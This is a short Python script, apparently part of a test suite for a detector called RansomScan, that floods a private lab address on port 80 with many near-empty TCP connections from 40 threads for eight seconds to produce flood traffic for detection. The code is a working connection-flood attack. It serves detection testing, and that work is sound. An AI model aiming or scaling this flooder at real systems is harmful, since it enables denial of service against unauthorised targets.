"""
flood_sim.py - traffic-flood simulator for RansomScan (attacker side)
Opens a very large number of near-empty TCP connections to one target port as fast as possible.
Unlike bruteforce_sim.py (slower, auth-like), this maximises connection RATE with almost no payload,
which is the signature of a flood / DoS-style attack: huge connection_rate, tiny packet counts,
very short flow durations.
Run as a normal user - no admin needed to open outbound sockets. Ctrl+C stops it early.
"""
import socket, time, threading

TARGET_IP   = "192.168.121.130"
TARGET_PORT = 80
DURATION    = 8          # seconds to flood for
WORKERS     = 40         # parallel threads opening connections

stop_at = 0
sent = [0]
lock = threading.Lock()

def worker():
    while time.time() < stop_at:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(0.5)
            s.connect((TARGET_IP, TARGET_PORT))
            try: s.sendall(b"x")
            except Exception: pass
            s.close()
            with lock: sent[0] += 1
        except Exception:
            pass

def main():
    global stop_at
    print(f"[*] Flooding {TARGET_IP}:{TARGET_PORT} for {DURATION}s with {WORKERS} workers")
    stop_at = time.time() + DURATION
    threads = [threading.Thread(target=worker, daemon=True) for _ in range(WORKERS)]
    for t in threads: t.start()
    for t in threads: t.join()
    print(f"[✓] Opened ~{sent[0]} connections. Check RansomScan's Flow Logs for FLOOD flows from this host.")

if __name__ == "__main__":
    main()
